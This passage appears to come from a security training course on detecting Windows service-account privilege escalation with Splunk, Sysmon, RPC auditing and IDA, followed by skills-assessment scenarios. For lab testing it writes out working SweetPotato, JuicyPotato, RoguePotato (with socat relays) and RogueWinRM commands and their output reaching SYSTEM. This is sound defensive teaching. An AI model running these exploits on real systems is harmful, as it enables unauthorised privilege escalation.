2. PetitPotato uses `CreateRpcBinding` to establish a client-side binding handle to the `\\pipe\\efsrpc` endpoint (the EfsRpc interface is also available via `\\pipe\\lsarpc`, `\\pipe\\samr`, `\\pipe\\lsass`, and `\\pipe\\netlogon` endpoints). It then uses `EfsRpcTrigger` to invoke the corresponding RPC call with the file path `\\\\localhost/pipe/petit\\C$\\wh0nqs.txt`.
3. The EfsRpc service performs authentication to the destination named pipe to access the file share.
4. PetitPotato impersonates the EfsRpc service using `ImpersonateNamedPipeClient` on the created named pipe.
5. PetitPotato duplicates the access token and executes the target command using `CreateProcessAsUser` or `CreateProcessWithTokenW`.

The diagram below schematically illustrates how `PetitPotato` operates:

![Diagram of PetitPotato attack flow: (1) create named pipe \\.\pipe\petit\pipe\srvsvc; (2) call EfsRpcOpenFileRaw to EfsRpc service (\pipe\efsrpc); (3) service connects to the pipe; (4) ImpersonateNamedPipeClient; (5) results in SYSTEM impersonation.](images/module-334-105.png)<br>


# Service Account Privilege Escalation - Detections
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Let's navigate to the bottom of the <u>previous</u> section and click on "<code>Click here to spawn the target system!</code>". Then, establish an RDP session to the target IP using the provided credentials. Most of the actions and commands covered from this point to the end of the section can be executed directly on the target system, offering a more complete and practical understanding of the concepts presented.</p>
    </div>
</div>

<u>Within the test VM, the compiled sample program and related tools can be found at the following paths:</u>

* **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`
* **SweetPotato.exe**: `C:\Users\Public\Executables\SweetPotato.exe`
* **RoguePotato.exe**: `C:\Users\Public\Executables\RoguePotato.exe`
* **RogueWinRM.exe**: `C:\Users\Public\Executables\RogueWinRM.exe`
* **juicypotato_exploit.pcapng**: `C:\Users\Administrator\Desktop\Network Dumps\juicypotato_exploit.pcapng`
* **combase.dll.i64**: `C:\Users\Administrator\Desktop\Executables\combase.dll.i64`

---

Based on the analysis of COM- and RPC-based privilege escalation techniques, Splunk detection rules can be developed to target different attack stages and attack surfaces.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.
</p>
    </div>
</div>

### Detecting SYSTEM Process Creation by Service Accounts

We can monitor `SYSTEM` process creation by a service account by searching the `main` index for events from the `Sysmon Operational log` (`Microsoft-Windows-Sysmon/Operational`) collected via the `XmlWinEventLog` input. The query filters for `process creation events` ([EventCode=1](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90001)) executed by the `SYSTEM account` where the `parent process` runs as `NT AUTHORITY\LOCAL SERVICE` and outputs a table displaying the `time`, `host`, `user`, `process name` and `PID`, and `parent process name` and `PPID`:

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 user=SYSTEM ParentUser="NT AUTHORITY\\LOCAL SERVICE"
| table _time, host, user, process, process_id, ParentUser, parent_process_name, parent_process_id
```

![Splunk search (Sysmon EventCode 1) showing one process-creation event on WS-1: SYSTEM runs C:\Windows\System32\cmd.exe (PID 3764) with parent NT AUTHORITY\LOCAL SERVICE, parent process RoguePotato.exe (PID 4356).](images/module-334-106.png)<br>

We can also monitor `SYSTEM` process creation by non-system parent accounts by searching for process creation events ([EventCode=1](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90001)) executed by the SYSTEM account where the parent user is not `NT AUTHORITY\SYSTEM` as follows:

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 user=SYSTEM ParentUser!="NT AUTHORITY\\SYSTEM"
| table _time, host, user, process, process_id, ParentUser, parent_process_name, parent_process_id
```

![Splunk Sysmon (EventCode 1) result showing on WS-1 a SYSTEM cmd.exe process (PID 3764) spawned by RoguePotato.exe (PID 4356) running as NT AUTHORITY\LOCAL SERVICE.](images/module-334-107.png)<br>

For testing purposes, we can use the [SweetPotato](https://github.com/CCob/SweetPotato) tool, which is a collection of native Windows privilege escalation techniques that allow a service account to escalate privileges to `SYSTEM`.

```shell
C:\Users\Public\Executables>SweetPotato.exe -e PrintSpoofer
SweetPotato by @_EthicalChaos_
  Orignal RottenPotato code and exploit by @foxglovesec
  Weaponized JuciyPotato by @decoder_it and @Guitro along with BITS WinRM discovery
  PrintSpoofer discovery and original exploit by @itm4n
  EfsRpc built on EfsPotato by @zcgonvh and PetitPotam by @topotam
[+] Attempting NP impersonation using method PrintSpoofer to launch c:\Windows\System32\cmd.exe
[+] Triggering notification on evil PIPE \\DC01/pipe/77425e78-fcb8-40c2-b841-a8533a709735
[+] Server connected to our evil RPC pipe
Impersonated DC01$
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!
```

```shell
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
corp\dc01$
```

### Detecting JuicyPotato Anonymous Logon

When JuicyPotato receives the NTLM authentication response, it processes the NTLM portion of the packet with [AcceptSecurityContext](https://learn.microsoft.com/en-us/windows/win32/api/sspi/nf-sspi-acceptsecuritycontext) to finalize the local negotiation and acquire a `SYSTEM` impersonation token. Because the relay to `RPCSS` is still active, the NTLM authentication response is also relayed to `RPCSS`.

![Diagram of Juicy Potato NTLM relay: a listener on port 4444 relays NTLM negotiate/challenge/auth between RPCSS (135) / IOXIDResolver and AcceptSecurityContext, resulting in SYSTEM impersonation.](images/module-334-110.png)<br>

The network packet capture file `juicypotato_exploit.pcapng` shows how JuicyPotato relays NTLM AUTH3 messages to `RPCSS` over port `135`:

![Wireshark packet details showing loopback traffic 127.0.0.1:55301 → 127.0.0.1:135 (DCERPC/RPCSS) with an AUTH3 fragment containing NTLMSSP_AUTH; packet list notes IOXIDResolver and a “malformed packet length” warning.](images/module-334-109.png)<br>

As a result, `anonymous logons` originating from `localhost` are effectively recorded:

![Windows Security Event 4624 (successful logon) showing Logon Type 3 with Impersonation level; New Logon: ANONYMOUS LOGON (NT AUTHORITY), from 127.0.0.1:51918, authenticated via NTLM/NTLMSSP.](images/module-334-108.png)<br>

On a system where JuicyPotato can be executed, specifically Windows versions **prior to Windows 10 version 1809 or Windows Server 2019**, JuicyPotato can be tested using the following command.


```shell
C:\>JuicyPotato.exe -l 4444 -t * -c {42CBFAA7-A4A7-47BB-B422-BD10E9D02700} -p C:\Windows\System32\cmd.exe
```

---
## Named Pipe Abuse Detection

Modern attacks such as `RoguePotato` or RPC abuse techniques like `PrintSpoofer` and `PetitPotato` rely on named pipe abuse to bypass named pipe validation checks and impersonate the `SYSTEM` account. The following detection strategies aim to identify rogue named pipe creation and connection events based on [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) telemetry and rogue named pipe patterns.

### Detecting Named Pipe Abuse

We can monitor for rogue named pipe creation and connection events by searching the `main` index for events from the `Sysmon Operational log` (`Microsoft-Windows-Sysmon/Operational`) collected via the `XmlWinEventLog` input. The query filters for `named pipe events` ([EventCode=17](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90017) or [EventCode=18](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90018)) where the `PipeName` matches `*\pipe\srvsvc`, `*\pipe\spoolss`, or `*\pipe\epmapper` and outputs a table displaying the `time`, `event type`, `process image`, `user`, and `pipe name`.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=17 OR EventCode=18) PipeName IN ("*\\pipe\\srvsvc","*\\pipe\\spoolss","*\\pipe\\epmapper") | table _time, EventType, Image, User, PipeName
```

![Splunk Sysmon search on WS-1 showing two named-pipe events for \RoguePotato\pipe\epmapper: CreatePipe by C:\Users\Public\RoguePotato.exe as NT AUTHORITY\LOCAL SERVICE, and ConnectPipe by System as NT AUTHORITY\SYSTEM (same timestamp).](images/module-334-111.png)<br>

We can also detect named pipe impersonation by correlating creation and connection events, filtering for `EventCode=17` not run by `NT AUTHORITY\SYSTEM` and `EventCode=18` run by `NT AUTHORITY\SYSTEM`, then aggregating by `PipeName` to map the `pipe server and client processes and users` and output only pipes where both events occurred.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=17 AND User!="NT AUTHORITY\\SYSTEM") OR (EventCode=18 AND User="NT AUTHORITY\\SYSTEM")
| stats 
    dc(EventCode) as dc,
    values(EventCode) as EventCode,
    values(User) as Users,
    values(Image) as Images,
    values(EventType) as EventTypes
  by PipeName
```

![Splunk Sysmon stats view showing two EventCode 17 (CreatePipe) entries by C:\Users\Public\Executables\RoguePotato.exe running as NT AUTHORITY\LOCAL SERVICE, for pipes \RoguePotato\pipe\epmapper and \winsock2\CatalogChangeListener-8ec-0.](images/module-334-112.png)<br>


Testing and event generation can be achieved by using the `RoguePotato` tool. As performed previously, first start the **`socat`** listener, then execute the tool as follows:

```shell
sudo socat tcp-listen:135,reuseaddr,fork tcp:10.129.239.22:9999
```

```shell
C:\Users\Public\Executables>RoguePotato.exe -r 10.10.16.15 -e "C:\Windows\system32\notepad.exe" -l 9999
[+] Starting RoguePotato...
[*] Creating Rogue OXID resolver thread
[*] Creating Pipe Server thread..
[*] Creating TriggerDCOM thread...
[*] Listening on pipe \\.\pipe\RoguePotato\pipe\epmapper, waiting for client to connect
[*] Starting RogueOxidResolver RPC Server listening on port 9999 ...
[*] Calling CoGetInstanceFromIStorage with CLSID:{4991d34b-80a1-4291-83b6-3328366b9097}
[*] IStoragetrigger written:104 bytes
[*] SecurityCallback RPC call
[*] ServerAlive2 RPC Call
[*] SecurityCallback RPC call
[*] ResolveOxid2 RPC call, this is for us!
[*] ResolveOxid2: returned endpoint binding information = ncacn_np:localhost/pipe/RoguePotato[\pipe\epmapper]
[*] Client connected!
[+] Got SYSTEM Token!!!
[*] Token has SE_ASSIGN_PRIMARY_NAME, using CreateProcessAsUser() for launching: C:\Windows\system32\notepad.exe
[+] RoguePotato gave you the SYSTEM powerz :D
```

### Detecting ResolveOxid Requests to External Hosts (Informational)

We can also detect RoguePotato’s external resolver communication by analyzing [`Zeek DCE/RPC telemetry`](https://github.com/zeek/zeek/blob/1a576f6c928a076415523a1a5eeda462a237f641/scripts/base/protocols/dce-rpc/consts.zeek#L289-L295), although prior exclusion of local network traffic may be required to reduce noise and focus on external connections.

```spl
index=zeek endpoint=IObjectExporter | table _time, src_ip, src_port, dest_ip, dest_port, endpoint, named_pipe, operation
```

In order to test this detection command, we can proceed to execute `RoguePotato` as follows. First, on workstation (PwnBox), we launch a `socat` listener:

```shell
sudo socat -v tcp-listen:135,reuseaddr,fork tcp:10.129.239.105:9999
```

Next, by using a terminal running in the context of a `service account`, we can execute `RoguePotato` to deliberately trigger the NTLM relay to `port 135`, initiating the attack path that targets the RPC endpoint mapper.


```shell
C:\Users\Public\PSTools>.\PsExec64.exe -i -u "nt authority\local service" cmd.exe

PsExec v2.43 - Execute processes remotely
Copyright (C) 2001-2023 Mark Russinovich
Sysinternals - www.sysinternals.com
```

```shell
C:\Users\Public\Executables\RoguePotato>whoami
nt authority\local service

C:\Users\Public\Executables\RoguePotato>RoguePotato.exe -r 10.129.235.210 -e "C:\Windows\system32\cmd.exe /c start cmd.exe" -l 9999
[+] Starting RoguePotato...
[*] Creating Rogue OXID resolver thread
[*] Creating Pipe Server thread..
[*] Creating TriggerDCOM thread...
[*] Listening on pipe \\.\pipe\RoguePotato\pipe\epmapper, waiting for client to connect
[*] Starting RogueOxidResolver RPC Server listening on port 9999 ...
[*] Calling CoGetInstanceFromIStorage with CLSID:{4991d34b-80a1-4291-83b6-3328366b9097}
[*] IStoragetrigger written:110 bytes
[*] SecurityCallback RPC call
[*] ResolveOxid2 RPC call, this is for us!
[*] ResolveOxid2: returned endpoint binding information = ncacn_np:localhost/pipe/RoguePotato[\pipe\epmapper]
[*] Client connected!
[+] Got SYSTEM Token!!!
[*] Token has SE_ASSIGN_PRIMARY_NAME, using CreateProcessAsUser() for launching: C:\Windows\system32\cmd.exe /c start cmd.exe
[+] RoguePotato gave you the SYSTEM powerz :D
```

### Monitoring CoGetInstanceFromIStorage API Calls

The [CoGetInstanceFromIStorage](https://learn.microsoft.com/en-us/windows/win32/api/objbase/nf-objbase-cogetinstancefromistorage) API function is implemented in `combase.dll`. We can use IDA on the test machine here to inspect the decompiled output of this function (`combase.dll.i64`).

```cpp
HRESULT __stdcall CoGetInstanceFromIStorage(
        COSERVERINFO *pServerInfo,
        CLSID *pClsid,
        IUnknown *punkOuter,
        DWORD dwClsCtx,
        struct IStorage *pstg,
        DWORD dwCount,
        MULTI_QI *pResults)
{
  tagSOleTlsData *ReservedForOle; // rax
  unsigned int CurrentThreadId; // eax
  unsigned int m_dwPreviousActivationType; // ebx
  int v14; // ecx
  HRESULT result; // eax
  _DWORD *v16; // rcx
  CActivationFilterContext activationContext; // [rsp+40h] [rbp-18h]

  CoVrfDllMainCheck();
  ReservedForOle = (tagSOleTlsData *)NtCurrentTeb()->ReservedForOle;
  if ( !ReservedForOle )
  {
    CurrentThreadId = GetCurrentThreadId();
    ReservedForOle = TLSPreallocateData(CurrentThreadId);
    if ( !ReservedForOle )
    {
      m_dwPreviousActivationType = activationContext.m_dwPreviousActivationType;
      result = 0x8007000E;
      goto LABEL_6;
    }
    NtCurrentTeb()->ReservedForOle = ReservedForOle;
    ReservedForOle->ppTlsSlot = &NtCurrentTeb()->ReservedForOle;
  }
  m_dwPreviousActivationType = ReservedForOle->dwActivationType;
  ReservedForOle->dwActivationType = m_dwPreviousActivationType | 4;
  v14 = ReservedForOle->dwFlags & 0x2000000;
  result = v14 != 0 ? 0x80004021 : 0;
  if ( !v14 )
    result = CComActivator::DoGetInstanceFromStorage(
               pServerInfo,
               pClsid,
               punkOuter,
               dwClsCtx,
               pstg,
               dwCount,
               pResults,
               0i64);
LABEL_6:
  v16 = NtCurrentTeb()->ReservedForOle;
  if ( v16 )
    v16[128] = m_dwPreviousActivationType;
  return result;
}
```

`CoGetInstanceFromIStorage` checks the `ReservedForOle` structure for the `Flags` and `ActivationType` values and then invokes the internal method `CComActivator::DoGetInstanceFromStorage`, which performs the core activation logic.

If we press _`X`_ or use _`right click → Jump to xref`_ to display cross-references on `CComActivator::DoGetInstanceFromStorage`, we can observe that another function, `CComActivator::StandardGetInstanceFromIStorage`, also invokes it:

![Disassembler “xrefs” window listing two call references to CComActivator::DoGetInstanceFromStorage: from CoGetInstanceFromStorage+DF and CComActivator::StandardGetInstanceFromStorage(...).](images/module-334-113.png)<br>


The `CComActivator::StandardGetInstanceFromIStorage` method can be accessed through the `IStandardActivator` interface and can be invoked in the same way as `CoGetInstanceFromIStorage`, allowing the same COM activation logic to be executed through multiple API paths.

To achieve better coverage with API monitoring, we need to track the execution of both `IStandardActivator::StandardGetInstanceFromIStorage` and `CoGetInstanceFromIStorage`. The [Windows API Monitoring and Hooking](https://academy.hackthebox.com/course/preview/windows-api-monitoring-and-hooking) module goes in depth in the realm of API monitoring.


```cpp
__int64 __fastcall CComActivator::StandardGetInstanceFromIStorage(
        CComActivator *this,
        _COSERVERINFO *pServerInfo,
        _GUID *pclsidOverride,
        IUnknown *punkOuter,
        unsigned int dwClsCtx,
        IStorage *pstg,
        unsigned int dwCount,
        tagMULTI_QI *pResults)
{
  int InstanceFromStorage; // ebx
  ActivationPropertiesIn actIn; // [rsp+40h] [rbp-AA8h] BYREF

  ActivationPropertiesIn::ActivationPropertiesIn(&actIn, 0, 0);
  actIn._toDelete = 0;
  actIn._fDestruct = 0;
  InstanceFromStorage = CComActivator::InitializeActivation(this, &actIn);
  if ( InstanceFromStorage >= 0 )
    InstanceFromStorage = CComActivator::DoGetInstanceFromStorage(
                            pServerInfo,
                            pclsidOverride,
                            punkOuter,
                            dwClsCtx,
                            pstg,
                            dwCount,
                            pResults,
                            &actIn);
  ActivationPropertiesIn::~ActivationPropertiesIn(&actIn);
  return (unsigned int)InstanceFromStorage;
}
```

Thus, in order to perform comprehensive and precise API monitoring, we need to monitor the execution of both `IStandardActivator::StandardGetInstanceFromIStorage` and `CoGetInstanceFromIStorage`.

![Diagram showing two functions—CoGetInstanceFromStorage and StandardGetInstanceFromStorage—both calling DoGetInstanceFromStorage.](images/module-334-114.png)<br>

---
## RPC Abuse to trigger SYSTEM Authentication Detection - T1134

Detecting RPC abuse used to trigger `SYSTEM authentication` for service account privilege escalation is challenging because most of the activity occurs locally or over `LPC`, limiting traditional telemetry. However, API monitoring can still be applied by tracking RPC client calls and their server-side counterparts, including `EfsRpcOpenFileRaw`, `EfsRpcEncryptFileSrv`, `EfsRpcDecryptFileSrv`, `EfsRpcQueryUsersOnFile`, `EfsRpcQueryRecoveryAgents`, `EfsRpcFileKeyInfo`, and `RpcRemoteFindFirstPrinterChangeNotificationEx`. 

In some cases, additional visibility can be achieved by configuring `RPC endpoint auditing`, such as by applying a filter to monitor access to the [EfsRpc](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-efsr/08796ba8-01c8-4872-9221-1000ec2eff31) service endpoint:

```shell
C:\Windows\system32> netsh rpc filter>add rule layer=um actiontype=permit audit=enable
Ok.

C:\Windows\system32> netsh rpc filter>add condition field=if_uuid matchtype=equal data=df1941c5-fe89-4e79-bf10-463657acf44d
Ok.

C:\Windows\system32> netsh rpc filter>add filter
FilterKey: ce52784a-1afd-11f0-b535-00c029e5b5dc
Ok.
```

Once the `Audit RPC Events` policy is enabled and the audit filter is applied, RPC activity is logged to the `Security Event Log`, providing details about the `subject account` and the `RPC interface` being accessed.

![Windows Security Event 5712 (“RPC was attempted”): LOCAL SERVICE (NT AUTHORITY, LogonId 0x3E5) via lsass.exe (PID 660); protocol ncacn_np; interface UUID {df1941c5-fe89-4e79-bf10-463657acf44d}; remote IP/port 0.0.0.0:0; Audit Success on SRV-1.corp.local.](images/module-334-116.png)<br>

Alternatively, we can use the `Microsoft-Windows-RPC ETW` logs to monitor RPC activity, although the high event volume can make analysis challenging.

![Windows Event Viewer “Event Properties – Event 5, RPC (Microsoft-Windows-RPC/Debug)” on SRV-1.corp.local showing ProcessID 6140 / ThreadID 4112 and EventData: InterfaceUuid {df1941c5-fe89-4e79-bf10-463657acf44d}, NetworkAddress \127.0.0.1, AuthenticationLevel 6, AuthenticationService 9, ImpersonationLevel 3.](images/module-334-115.png)<br>

---
## RPCSS Process Access

When `RoguePotato` forces `RPCSS` to authenticate to a rogue `epmapper` named pipe, it impersonates the `NT AUTHORITY\NETWORK SERVICE` identity to steal a `SYSTEM` token from the `RPCSS` process. This search is intended to detect cases in which a process running as `NT AUTHORITY\NETWORK SERVICE` accesses the `RPCSS` process.

The Splunk query below searches the `main` index for Sysmon events. It looks for either [EventCode 10](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90010), where the `TargetUser` is `NT AUTHORITY\NETWORK SERVICE` but the `SourceUser` is not `NT AUTHORITY\SYSTEM`, or [EventCode 1](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90001), where the process matches `svchost.exe -k RPCSS -p`. It then creates a new field, `target_process_id`, by combining `TargetProcessId` and `process_id`. The query aggregates events by `target_process_id`, collecting lists of process IDs, process images, and user accounts, and calculates `dc`, which counts the distinct number of event codes for each target. Finally, it filters them to keep only targets with more than one distinct event (`dc > 1`) and removes the temporary `dc` field from the results.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" ((EventCode=10 AND TargetUser="NT AUTHORITY\\NETWORK SERVICE" AND NOT SourceUser IN ("NT AUTHORITY\\SYSTEM")) OR (EventCode=1 AND process="*svchost.exe -k RPCSS -p")) | eval target_process_id=coalesce(TargetProcessId, process_id) | stats dc(EventCode) as dc, values(SourceProcessId) as SourceProcessId, values(SourceImage) as SourceImage, values(TargetProcessId) as TargetProcessId, values(TargetImage) as TargetImage, values(SourceUser) as SourceUser, values(TargetUser) as TargetUser, values(process) as process by target_process_id
```

The query indeed returns the executable `RoguePotato.exe`:

![Splunk Sysmon stats correlating events where C:\Users\Public\Executables\RoguePotato.exe (SourceUser NT AUTHORITY\LOCAL SERVICE, SourceProcessId 2284/4048) targets C:\Windows\System32\svchost.exe (RPCSS) (TargetProcessId 900, TargetUser NT AUTHORITY\NETWORK SERVICE).](images/module-334-117.png)<br>

---
## Rogue WinRM Listener Detection

The rogue `WinRM` listener can be detected by using `Sysmon network logs` by searching for network connection events where the destination port is `5985` and the `Initiated` flag is set to `false`.


The following Splunk query searches the `main` index for events from the `Sysmon Operational log` (`Microsoft-Windows-Sysmon/Operational`), where [EventCode=3](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=90003), the destination port is `5985`, and the `Initiated` flag is `false`. It `aggregates` the results by `process_id`, counting the number of events and collecting lists of source IPs, source ports, destination IPs, destination ports, process images, protocols, and `Initiated` flags to identify processes that are receiving inbound WinRM connections.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=3 AND dest_port=5985 AND Initiated=false
| stats count, values(src_ip) as src_ips, values(src_port) as src_ports, values(dest_ip) as dest_ips, values(dest_port) as dest_ports, values(Image) as Images, values(protocol) as protocols, values(Initiated) as Initiated by process_id
```

The Splunk query indeed returns the process name `RogueWinRM.exe` among the results:


| process_id | count | src_ips                                                                 | src_ports                                                                 | dest_ips                                                                                               | dest_ports | Images                                         | protocols | Initiated |
|------------|-------|-------------------------------------------------------------------------|---------------------------------------------------------------------------|--------------------------------------------------------------------------------------------------------|------------|------------------------------------------------|-----------|-----------|
| 10144      | 1     | 127.0.0.1                                                              | 64119                                                                     | 127.0.0.1                                                                                             | 5985       | \<unknown process\>                            | ip        | false     |
| 4          | 83    | 0:0:0:0:0:0:0:1<br>192.168.127.132                                      | 49160<br>49161<br>49323<br>49324<br>49528<br>49529<br>49729<br>[...] | 0:0:0:0:0:0:0:1<br>192.168.127.132<br>192.168.127.170<br>192.168.127.185 | 5985       | System                                         | ip        | false     |
| 5068       | 1     | 127.0.0.1                                                              | 62827                                                                     | 127.0.0.1                                                                                             | 5985       | C:\Users\Public\Executables\RogueWinRM.exe     | ip        | false     |
| 5132       | 1     | 127.0.0.1                                                              | 65062                                                                     | 127.0.0.1                                                                                             | 5985       | C:\Users\Public\Executables\RogueWinRM.exe     | ip        | false     |
| 9828       | 1     | 127.0.0.1                                                              | 63681                                                                     | 127.0.0.1                                                                                             | 5985       | C:\Users\Public\Executables\RogueWinRM.exe     | ip        | false     |


Since `Sysmon` can sometimes fail to capture the correct `Image` path, we can correlate `network connection events` (`EventCode=3` with `dest_port=5985` and `Initiated=false`) with `process creation events` (`EventCode=1`) by aggregating them per `process_id` and collecting lists of source and destination IPs and ports, process images, protocols, `Initiated` flags, and process names to improve detection accuracy.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
(EventCode=3 AND dest_port=5985 AND Initiated=false) OR EventCode=1 AND host="DC01"
| stats dc(EventCode) as dc,
        values(src_ip) as src_ip,
        values(src_port) as src_port,
        values(dest_ip) as dest_ip,
        values(dest_port) as dest_port,
        values(Image) as Image,
        values(protocol) as protocol,
        values(Initiated) as Initiated,
        values(process) as process,
        values(host) as host
  by process_id
| where dc > 1
```

This produces a result table that correctly returns the process `RogueWinRM.exe`.

| process_id | dc | src_ip    | src_port | dest_ip   | dest_port | Image                                                                 | protocol | Initiated | process                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | host |
|------------|----|-----------|----------|-----------|-----------|-----------------------------------------------------------------------|----------|-----------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|------|
| 10144      | 2  | 127.0.0.1 | 64119    | 127.0.0.1 | 5985      | \<unknown process\><br>C:\Users\Public\Executables\RogueWinRM.exe      | ip       | false     | RogueWinRM.exe -p cmd.exe                                                                                                                                                                                                                                                                                                                                                                                                                                                  | DC01 |
| 6136       | 2  | 127.0.0.1 | 49484    | 127.0.0.1 | 5985      | C:\Users\Public\Executables\RogueWinRM.exe                              | ip       | false     | RogueWinRM.exe -p cmd.exe                                                                                                                                                                                                                                                                                                                                                                                                                                                  | DC01 |
| 9828       | 2  | 127.0.0.1 | 63681    | 127.0.0.1 | 5985      | C:\Users\Public\Executables\RogueWinRM.exe                              | ip       | false     | RogueWinRM.exe -p cmd.exe                                                                                                                                                                                                                                                                                                                                                                                                                                                  | DC01 |


Alternatively, the Rogue WinRM listener can also be detected by using Windows Filtering Platform (WFP) logs.

Testing can be performed by using the `RogueWinRM.exe` binary, noting that the `WinRM` service, which is enabled by default on the lab Windows version, must be disabled because it occupies TCP port `5985`, and that the `BITS` service should be restarted to trigger authentication to the rogue WinRM server.

```shell
C:\Users\Public\Executables>RogueWinRM.exe -p cmd.exe

Listening for connection on port 5985 ...

Received http negotiate request

Sending the 401 http response with ntlm type 2 challenge

Received http packet with ntlm type3 response

Using ntlm type3 response in AcceptSecurityContext()

BITS triggered!

[+] authResult 0
NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
```


# Skills Assessment - Part 1
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Scroll to the bottom of this section and click on 
            "<code>Click here to spawn the target system!</code>" to start the 
            <code>ACADEMY-PETA-UAC</code> machine. Once the target is running, you can complete this skills assessment directly on the target system.
        </p>
    </div>
</div>

---
## Context

You are tasked with investigating an attack that involved a privilege escalation through a UAC bypass. Using Splunk, design detection queries to answer the questions below. The attack occurred on `July 3, 2024`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code> for which inbound and outbound traffic is allowed. You can then access the Splunk web interface from your browser outside of RDP at <code>http://10.XX.XX.XX:8000/en-US/app/search/</code>.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">As with the previous example Splunk queries that were showcased, the index to use for the entire skills assessment remains <code>main</code>.</p>
    </div>
</div>


# Skills Assessment - Part 2
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Scroll to the bottom of this section and click on 
            "<code>Click here to spawn the target system!</code>" to start the 
            <code>ACADEMY-PETA-ACCESSTOKENS</code> machine. Once the target is running, you can complete this skills assessment directly on the target system.
        </p>
    </div>
</div>

---

## Context

You are responsible for analyzing an attack that involved privilege escalation through access token manipulation. The attack occurred on `September 12, 2024`, between `00:50:00` and `01:05:00`. Using Splunk, build detection rules to answer the questions below.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code> for which inbound and outbound traffic is allowed. You can then access the Splunk web interface from your browser outside of RDP at <code>http://10.XX.XX.XX:8000/en-US/app/search/</code>.</p>
    </div>
</div>


# Skills Assessment - Part 3
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Scroll to the bottom of this section and click on 
            "<code>Click here to spawn the target system!</code>" to start the 
            <code>ACADEMY-PETA-SRVCACC</code> machine. Once the target is running, you can complete this skills assessment directly on the target system.
        </p>
    </div>
</div>

---
## Context

You are responsible for investigating an attack that occurred on the host `SRV-2`, where the attacker performed a privilege escalation that allowed the execution of privileged actions on `April 18, 2025`, between `01:50:00` and `02:30:00`. Your goal is to determine whether `service accounts` were used as the privilege escalation vector. Investigate this activity by using `Splunk` and answer the questions below.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code> for which inbound and outbound traffic is allowed. You can then access the Splunk web interface from your browser outside of RDP at <code>http://10.XX.XX.XX:8000/en-US/app/search/</code>.</p>
    </div>
</div>


